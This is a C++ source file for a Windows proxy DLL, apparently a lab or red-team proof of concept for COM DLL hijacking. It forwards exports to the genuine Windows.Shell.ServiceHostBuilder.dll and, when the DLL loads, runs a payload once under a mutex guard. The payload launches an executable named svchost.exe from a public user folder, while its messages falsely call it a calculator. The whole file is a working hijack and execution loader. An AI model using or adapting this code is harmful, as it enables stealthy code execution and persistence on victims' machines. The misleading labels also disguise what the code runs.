#include <windows.h>
                #include <iostream>

extern "C" FARPROC proxy_fns[3];

FARPROC proxy_fns[3] = { 0 };

static HMODULE realDll = NULL;

// Named mutex: first opener keeps the handle open forever (intentional leak).
// While any process still holds it, later loads see ERROR_ALREADY_EXISTS and skip.
static const char kPayloadMutexName[] = "Local\\AutoCOM_ProxyPayload_Once";

DWORD WINAPI LabThread(LPVOID)
{
    // Initialize startup and process information structures
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;

    LPCWSTR appName = L"C:\\Users\\Public\\Documents\\svchost.exe";

    // Attempt to create the process
    bool success = CreateProcessW(
        appName,      // Application name
        NULL,         // Command line arguments
        NULL,         // Process handle not inheritable
        NULL,         // Thread handle not inheritable
        FALSE,        // Set handle inheritance to FALSE
        0,            // No creation flags
        NULL,         // Use parent's environment block
        NULL,         // Use parent's starting directory 
        &si,          // Pointer to STARTUPINFO
        &pi           // Pointer to PROCESS_INFORMATION
    );

    if (success) {
        std::cout << "Calculator launched successfully." << std::endl;
        
        // IMPORTANT: Close the handles if you don't need to track the process.
        // Failing to do this causes a resource leak in your application.
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        std::cerr << "Failed to launch calculator. Error: " << GetLastError() << std::endl;
    }
    return 0;
}

static void TryRunPayloadOnce()
{
    HANDLE hMutex = CreateMutexA(NULL, FALSE, kPayloadMutexName);
    if (!hMutex)
    {
        return;
    }

    if (GetLastError() == ERROR_ALREADY_EXISTS)
    {
        CloseHandle(hMutex);
        return;
    }

    // Do not CloseHandle(hMutex): keep the mutex alive for this process lifetime.
    CreateThread(NULL, 0, LabThread, NULL, 0, NULL);
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved)
{
    if (reason == DLL_PROCESS_ATTACH)
    {
        DisableThreadLibraryCalls(hModule);

        realDll = LoadLibraryA("C:\\Windows\\System32\\Windows.Shell.ServiceHostBuilder.dll");

        if (!realDll)
        {
            return FALSE;
        }

        proxy_fns[0] = GetProcAddress(realDll, "DllCanUnloadNow");
        proxy_fns[1] = GetProcAddress(realDll, "DllGetClassObject");
        proxy_fns[2] = GetProcAddress(realDll, "GetProxyDllInfo");

        TryRunPayloadOnce();
    }

    if (reason == DLL_PROCESS_DETACH)
    {
        if (realDll)
        {
            FreeLibrary(realDll);
        }
    }

    return TRUE;
}
